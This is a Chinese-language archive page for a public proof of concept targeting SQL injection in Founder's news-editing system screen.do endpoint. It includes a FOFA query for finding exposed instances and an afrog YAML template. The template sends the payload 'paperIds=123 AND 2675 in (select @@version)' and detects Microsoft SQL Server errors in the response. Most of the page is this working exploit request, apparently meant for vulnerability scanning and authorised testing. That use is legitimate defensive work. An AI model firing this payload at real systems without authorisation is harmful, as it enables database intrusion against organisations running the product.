---
title: 'founder-screen-do-sqli: 方正畅享全媒体新闻采编系统 screen.do sql注入'
cve: ''
severity: 高危
type: ''
vendor: 方正
product: Founder Screen Do
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-screen-do-sqli.yaml
biupoc_url: https://poc.biu.life/ti/PCsHQs0uMENGqRAfRhZv5s0NbJPq_52zvoLl0NJMoi-Vsfgcv-52ykkr5mQsq7bNghVw8CL1_FZBqpa5DPj5cM7y6R8HCHx1De24sH7UO_2rrsOjHPd8RbUopQm93Fzw3llgg4aicHLdEYs
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9Fscreen.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3644958.html
- http://152.67.113.27/articles/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F+screendo+SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%EF%BC%88%E9%99%84%E8%84%9A%E6%9C%AC%EF%BC%89_11573906_csdn.html
- http://www.aqtd.com/nd.jsp?id=7624
- https://cn-sec.com/archives/tag/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F
- https://cn-sec.com/archives/3645158.html
---

# founder-screen-do-sqli: 方正畅享全媒体新闻采编系统 screen.do sql注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PCsHQs0uMENGqRAfRhZv5s0NbJPq_52zvoLl0NJMoi-Vsfgcv-52ykkr5mQsq7bNghVw8CL1_FZBqpa5DPj5cM7y6R8HCHx1De24sH7UO_2rrsOjHPd8RbUopQm93Fzw3llgg4aicHLdEYs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Founder Screen Do
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

方正畅享全媒体新闻采编系统 screen.do sql注入fofa: app="FOUNDER-全媒体采编系统"

## PoC

```yaml
id: founder-screen-do-sqli

info:
  name: 方正畅享全媒体新闻采编系统 screen.do sql注入
  author: zan8in
  severity: high
  verifide: true
  description: |-
    方正畅享全媒体新闻采编系统 screen.do sql注入
    fofa: app="FOUNDER-全媒体采编系统"
  tags: 方正,方正畅享全媒体新闻采编系统,sqli
  created: 2025/03/10

rules:
  r0:
    request:
      method: POST
      path: /newsedit/newsplan/screen.do
      body: method=getPaperLayoutList&pageNo=1&pageSize=5&paperDate=2022-11-30&paperIds=123+AND+2675+in+(select+@@version)&terminalType=123
    expression: response.status == 200 && response.body.ibcontains(b'"error_info":') && response.body.ibcontains(b"microsoft sql server")
expression: r0()
```

独立文件：[`pocs/2025/2025_founder-screen-do-sqli-方正畅享全媒体新闻采编系统-screen-do-sql注入.yaml`](../../pocs/2025/2025_founder-screen-do-sqli-方正畅享全媒体新闻采编系统-screen-do-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-screen-do-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9Fscreen.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3644958.html
- http://152.67.113.27/articles/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F+screendo+SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%EF%BC%88%E9%99%84%E8%84%9A%E6%9C%AC%EF%BC%89_11573906_csdn.html
- http://www.aqtd.com/nd.jsp?id=7624
- https://cn-sec.com/archives/tag/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F
- https://cn-sec.com/archives/3645158.html
